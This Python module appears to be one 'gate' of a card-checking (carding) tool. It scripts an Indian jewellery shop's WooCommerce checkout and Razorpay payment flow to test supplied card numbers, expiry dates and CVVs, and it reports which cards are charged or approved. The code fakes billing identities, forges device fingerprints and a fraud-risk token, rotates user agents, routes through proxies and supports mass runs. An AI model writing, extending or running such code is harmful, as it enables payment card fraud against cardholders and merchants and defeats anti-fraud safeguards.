import base64
import hashlib
import json
import random
import re
import string
import time

from app.core import result as R
from app.gates import gate
from app.core import result as R
from app.gates import gate
from app.gates.razorpay_reasons import label as reason_label
from app.gates.razorpay_reasons import settle
from app.transport.http import fetch

CHALLENGE = R.CHALLENGE
CARD_REQUIRES_ONLINE_PIN = "CARD_REQUIRES_ONLINE_PIN"
CHARGED = R.CHARGED
APPROVED = R.APPROVED
DECLINED = R.DECLINED
INSUFFICIENT_FUNDS = R.INSUFFICIENT_FUNDS
INVALID_CC_FORMAT = R.INVALID_CC_FORMAT
INVALID_EXPIRY = R.INVALID_EXPIRY
NO_RESPONSE = R.NO_RESPONSE
PROCESSING_ERROR = R.PROCESSING_ERROR
SESSION_EMPTY = R.SESSION_EMPTY

BASE = "https://jewelhubstudio.com"

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
)

CHECKOUT_HEADERS = {
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Accept-Language": "en-US,en;q=0.9",
    "Cache-Control": "no-cache",
    "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundarywjj3I8yBCxCLJetC",
    "Pragma": "no-cache",
    "Upgrade-Insecure-Requests": "1",
}

PRODUCT_BOUNDARY = "----WebKitFormBoundarywjj3I8yBCxCLJetC"


def _boundary_body():
    parts = []
    for name, value in (("quantity", "1"), ("add-to-cart", "16702"), ("add-to-cart", "16702")):
        parts.append(f"------WebKitFormBoundarywjj3I8yBCxCLJetC")
        parts.append(f'Content-Disposition: form-data; name="{name}"')
        parts.append("")
        parts.append(value)
    parts.append(f"------WebKitFormBoundarywjj3I8yBCxCLJetC--")
    return "\r\n".join(parts) + "\r\n"


COOKIE_JAR = {}


def _remember_cookies(response):
    for header in response.headers.getall("Set-Cookie", []) if hasattr(response.headers, "getall") else []:
        name, _, rest = header.partition("=")
        COOKIE_JAR[name.strip()] = rest.split(";", 1)[0]


def _cookie_header():
    return "; ".join(f"{k}={v}" for k, v in COOKIE_JAR.items())


def _random_string(length):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(length))


def _device_id():
    seed = hashlib.md5(f"{int(time.time() * 3200)}{random.random()}".encode()).hexdigest()
    return f"1.{seed}.{int(time.time() * 3200)}.{random.randint(32000000, 99999999)}"


def _parse_card(raw):
    text = (raw or "").strip()
    parts = re.split(r"[|/:\s]+", text)
    if len(parts) < 4:
        return None
    number = "".join(ch for ch in parts[0] if ch.isdigit())
    month = "".join(ch for ch in parts[1] if ch.isdigit())
    year = "".join(ch for ch in parts[2] if ch.isdigit())
    cvv = "".join(ch for ch in parts[3] if ch.isdigit())
    if len(number) < 13 or len(number) > 19:
        return None
    if not month or not year or not cvv:
        return None
    if len(year) == 4:
        year = year[2:]
    return number, month.zfill(2), year, cvv


def _luhn(number):
    total = 0
    for index, char in enumerate(reversed(number)):
        value = int(char)
        if index % 2 == 1:
            value *= 2
            if value > 9:
                value -= 9
        total += value
    return total % 10 == 0


def validate_card(number, month, year):
    if not number.isdigit() or not (13 <= len(number) <= 19):
        return INVALID_CC_FORMAT
    if not _luhn(number):
        return INVALID_CC_FORMAT
    try:
        month_value = int(month)
    except (TypeError, ValueError):
        return INVALID_EXPIRY
    if month_value < 1 or month_value > 12:
        return INVALID_EXPIRY
    full_year = int(year) if len(year) == 4 else 2000 + int(year)
    now = time.localtime()
    if full_year < now.tm_year or (full_year == now.tm_year and month_value < now.tm_mon):
        return INVALID_EXPIRY
    return None


async def _first_page(proxy):
    headers = dict(CHECKOUT_HEADERS)
    headers["User-Agent"] = random.choice(USER_AGENTS)
    headers["Origin"] = BASE
    headers["Referer"] = f"{BASE}/product/rakhi-jewellery-gift-box-pattern-4/"
    response = await fetch(
        "POST",
        f"{BASE}/product/rakhi-jewellery-gift-box-pattern-4/",
        headers=headers,
        data=_boundary_body(),
        proxy=proxy,
    )
    if response.status != 200:
        raise ValueError(f"SITE_HTTP_{response.status}")
    _remember_cookies(response)
    return response


async def _checkout_page(proxy):
    headers = {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Referer": f"{BASE}/product/rakhi-jewellery-gift-box-pattern-4/",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": random.choice(USER_AGENTS),
    }
    headers["Cookie"] = _cookie_header()
    response = await fetch("GET", f"{BASE}/checkout/", headers=headers, proxy=proxy)
    if response.status != 200:
        raise ValueError(f"CHECKOUT_HTTP_{response.status}")
    _remember_cookies(response)
    return response


async def _create_order(proxy, email, phone, amount, cart_id, nonce):
    headers = {
        "Accept": "application/json, */*;q=0.1",
        "Content-Type": "application/json",
        "Origin": BASE,
        "Referer": f"{BASE}/checkout/",
        "Cookie": _cookie_header(),
        "Nonce": nonce,
    }
    payload = {
        "additional_fields": {},
        "billing_address": {
            "first_name": "Rahul",
            "last_name": "S",
            "company": "",
            "address_1": "99, Promenade Road, Near Thoms Bakry, Frazer Town",
            "address_2": "",
            "city": "Bangalore",
            "state": "KA",
            "postcode": "560033",
            "country": "IN",
            "email": email,
            "phone": phone,
        },
        "create_account": False,
        "customer_note": "",
        "customer_password": "",
        "shipping_address": {
            "first_name": "Rahul",
            "last_name": "S",
            "company": "",
            "address_1": "99, Promenade Road, Near Thoms Bakry, Frazer Town",
            "address_2": "",
            "city": "Bangalore",
            "state": "KA",
            "postcode": "560033",
            "country": "IN",
            "phone": phone,
        },
        "expected_total": "32000",
        "payment_method": "razorpay",
        "payment_data": [{"key": "wc-razorpay-new-payment-method", "value": False}],
        "cart_id": cart_id,
        "nonce": nonce,
    }
    response = await fetch(
        "POST",
        f"{BASE}/wp-json/wc/store/v1/checkout?_locale=site",
        headers=headers,
        json=payload,
        proxy=proxy,
    )
    if response.status != 200:
        raise ValueError(f"ORDER_HTTP_{response.status} {response.text[:400]}")
    return json.loads(response.text)



async def _order_pay(proxy, order_id, order_key):
    headers = {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Cache-Control": "no-cache",
        "Pragma": "no-cache",
        "Referer": f"{BASE}/checkout/",
        "User-Agent": random.choice(USER_AGENTS),
        "Cookie": _cookie_header(),
    }
    response = await fetch(
        "GET",
        f"{BASE}/checkout/order-pay/{order_id}/?key={order_key}",
        headers=headers,
        proxy=proxy,
    )
    if response.status != 200:
        raise ValueError(f"ORDERPAY_HTTP_{response.status}")
    return response


KEYLESS_HEADER = (
    "api_v1:KzXmzqcw1by1S44tb/N9WQhWtUHwmy9yqkl9Izr3C8P2s1A1bpGkvmj5TLmZPZYlEdB9Hm+"
    "TQyEMj5G+yfOB6B9yqhItUQ=="
)


async def _razorpay_session(proxy, key_id):
    headers = {
        "Referer": f"{BASE}/checkout/",
        "Sec-Fetch-Dest": "iframe",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "cross-site",
        "Upgrade-Insecure-Requests": "1",
    }
    params = {
        "traffic_env": "production",
        "checkout_v2": "1",
        "new_session": "1",
        "keyless_header": KEYLESS_HEADER,
        "rzp_device_id": _device_id(),
        "unified_session_id": _random_string(14),
    }
    response = await fetch(
        "GET",
        "https://api.razorpay.com/v1/checkout/public",
        headers=headers,
        params=params,
        proxy=proxy,
    )
    if response.status != 200:
        raise ValueError(f"RAZORPAY_HTTP_{response.status}")
    return response.text


async def _iin(proxy, order_id, session_token, keyless_header, number):
    iin = number[:6]
    params = {
        "x_entity_id": order_id,
        "session_token": session_token,
        "keyless_header": keyless_header,
        "iin": iin,
    }
    response = await fetch(
        "GET",
        "https://api.razorpay.com/v1/standard_checkout/payment/iin",
        headers={
            "Accept": "*/*",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://api.razorpay.com",
            "Referer": "https://api.razorpay.com/v1/checkout/public",
            "x-session-token": session_token,
        },
        proxy=proxy,
    )
    if response.status != 200:
        return None
    try:
        return json.loads(response.text)
    except ValueError:
        return None


def _risk_token(session_id, device_id):
    import time as _time

    sardine = {
        "name": "sardine",
        "metadata": {
            "session_id": session_id,
            "device_id": device_id,
            "timestamp": int(_time.time() * 3200),
            "screen_resolution": "1920x1080",
            "color_depth": 24,
            "timezone_offset": -330,
            "languages": ["en-US", "en"],
            "hardware_concurrency": 8,
            "device_memory": 8,
            "touch_support": False,
            "platform": "browser",
        },
    }
    return base64.b64encode(json.dumps([sardine]).encode()).decode()


def _parse_proxy(raw):
    return raw or None



async def _submit_payment(proxy, order_id, session_token, keyless_header, card, key_id=None, amount=None):
    number, month, year, cvv = card
    email = _random_string(10) + "@gmail.com"
    phone = "+91" + "".join(random.choice(string.digits) for _ in range(10))
    name = _random_string(random.randint(4, 8))
    device_id = _device_id()
    checkout_id = _random_string(14)
    payload = {
        "contact": phone,
        "email": email,
        "currency": "INR",
        "_[checkout_id]": checkout_id,
        "_[device.id]": device_id,
        "_[library]": "checkoutjs",
        "_[library_src]": "",
        "_[current_script_src]": "",
        "_[platform]": "browser",
        "_[is_magic_script]": "false",
        "_[os]": "windows",
        "_[referer]": f"{BASE}/checkout/",
        "_[shield][fhash]": hashlib.sha1(f"{order_id}{random.random()}".encode()).hexdigest(),
        "_[shield][tz]": "330",
        "_[device_id]": device_id,
        "_[request_index]": "1",
        "order_id": order_id,
        "amount": str(amount),
        "user_risk_providers_token": _risk_token(checkout_id, device_id),
        "method": "card",
        "card[number]": number,
        "card[cvv]": cvv,
        "card[name]": name,
        "card[expiry_month]": month,
        "card[expiry_year]": year if len(year) == 4 else f"20{year}",
        "save": "0",
    }
    response = await fetch(
        "POST",
        "https://api.razorpay.com/v1/standard_checkout/payments/create/ajax",
        params={
            "key_id": key_id or order_id,
            "x_entity_id": order_id,
            "session_token": session_token,
            "keyless_header": keyless_header,
        },
        headers={
            "Accept": "application/json",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://api.razorpay.com",
            "Referer": "https://api.razorpay.com/v1/checkout/public",
            "x-session-token": session_token,
        },
        data=payload,
        proxy=proxy,
    )
    if response.status != 200:
        raise ValueError(f"PAYMENT_HTTP_{response.status} {response.text[:300]}")
    return json.loads(response.text)


async def razorpay_check(cc, proxy=None, site=BASE):
    card = _parse_card(cc)
    if card is None:
        return {"Response": INVALID_CC_FORMAT, "Result": DECLINED}
    invalid = validate_card(card[0], card[1], card[3] and card[2])
    if invalid:
        return {"Response": invalid, "Result": DECLINED}

    try:
        first = await _first_page(proxy)
    except Exception as error:
        return {"Response": NO_RESPONSE, "Result": PROCESSING_ERROR, "message": str(error)}

    try:
        checkout = await _checkout_page(proxy)
    except Exception as error:
        return {"Response": NO_RESPONSE, "Result": PROCESSING_ERROR, "message": str(error)}

    email = _random_string(10) + "@gmail.com"
    phone = "+91" + "".join(random.choice(string.digits) for _ in range(10))
    cart_match = re.search(r'name="add-to-cart"\s+value="(\d+)"', first.text)
    cart_id = cart_match.group(1) if cart_match else "16702"
    nonce_match = re.search(r"""storeApiNonce:\s*[\'"]([^\'"]+)""", checkout.text)
    nonce = nonce_match.group(1) if nonce_match else ""
    try:
        order = await _create_order(proxy, email, phone, 3200, cart_id, nonce)
    except Exception as error:
        return {"Response": PROCESSING_ERROR, "Result": PROCESSING_ERROR, "message": str(error)}

    order_id = None
    order_key = None
    if isinstance(order, dict):
        order_id = order.get("order_id") or (order.get("order") or {}).get("id")
        order_key = order.get("order_key")
    if not order_id or not order_key:
        return {"Response": SESSION_EMPTY, "Result": DECLINED}

    try:
        pay_page = await _order_pay(proxy, order_id, order_key)
    except Exception as error:
        return {"Response": NO_RESPONSE, "Result": PROCESSING_ERROR, "message": str(error)}

    key_match = re.search(r"rzp_(?:live|test)_[A-Za-z0-9]+", pay_page.text)
    if not key_match:
        return {"Response": SESSION_EMPTY, "Result": DECLINED}
    key_id = key_match.group(0)
    rzp_match = re.search(r"order_[A-Za-z0-9]{14}", pay_page.text)
    rzp_order = rzp_match.group(0) if rzp_match else None
    payable = 32000

    try:
        checkout_html = await _razorpay_session(proxy, KEYLESS_HEADER)
    except Exception as error:
        return {"Response": NO_RESPONSE, "Result": PROCESSING_ERROR, "message": str(error)}

    session_token = None
    for pattern in (r'window\.session_token\s*=\s*"([^"]+)"', r'session_token\s*=\s*"([^"]+)"'):
        match = re.search(pattern, checkout_html)
        if match:
            session_token = match.group(1)
            break
    if not session_token:
        return {"Response": SESSION_EMPTY, "Result": DECLINED}

    entity = rzp_order or order_id
    iin_data = await _iin(proxy, entity, session_token, KEYLESS_HEADER, card[0])

    try:
        result = await _submit_payment(
            proxy, entity, session_token, KEYLESS_HEADER, card, key_id, payable
        )
    except Exception as error:
        return {"Response": PROCESSING_ERROR, "Result": PROCESSING_ERROR, "message": str(error)}

    outcome = _classify(result)
    if outcome.get("Result") == CHALLENGE or outcome.get("url") or result.get("redirect"):
        return {"Response": CHALLENGE, "Result": DECLINED}
    return outcome


def _classify(payload):
    if not isinstance(payload, dict):
        return {"Response": PROCESSING_ERROR, "Result": PROCESSING_ERROR}

    if payload.get("razorpay_payment_id"):
        return {
            "Response": "Payment Successful",
            "Result": CHARGED,
            "PaymentId": payload.get("razorpay_payment_id"),
        }

    error = payload.get("error")
    if isinstance(error, dict):
        description = error.get("description")
        reason = error.get("reason")
        code = settle(description, reason)
        if code in (R.CHARGED, R.APPROVED):
            return {"Response": reason_label(description, reason), "Result": code}
        return {
            "Response": reason_label(description, reason),
            "Result": DECLINED,
            "code": code,
            "url": (payload.get("request") or {}).get("url"),
        }

    request = payload.get("request") or {}
    if request.get("url"):
        return {"Response": CHALLENGE, "Result": DECLINED, "url": request["url"]}

    return {"Response": DECLINED, "Result": DECLINED}

@gate("razorpay-10", "Razorpay Rs 10", category="charge", price="10", mass=True, timeout=120.0)
async def razorpay_10(req):
    card = req.card
    if card is None:
        return R.INVALID_CC_FORMAT
    raw = f"{card.number}|{card.month}|{card.year}|{card.cvv}"
    proxy = req.proxy.url if req.proxy else None
    outcome = None
    for attempt in range(2):
        outcome = await razorpay_check(raw, proxy, req.site or BASE)
        if isinstance(outcome, dict) and outcome.get("Result") in (R.CHARGED, R.APPROVED):
            return outcome
        code = str((outcome or {}).get("Response") or "") if isinstance(outcome, dict) else str(outcome)
        if code not in (R.PROCESSING_ERROR, R.NO_RESPONSE, R.SESSION_EMPTY, R.PROCESSING_ERROR):
            return outcome
        if attempt == 0:
            import asyncio
            await asyncio.sleep(0.4)
    return outcome if outcome is not None else R.PROCESSING_ERROR
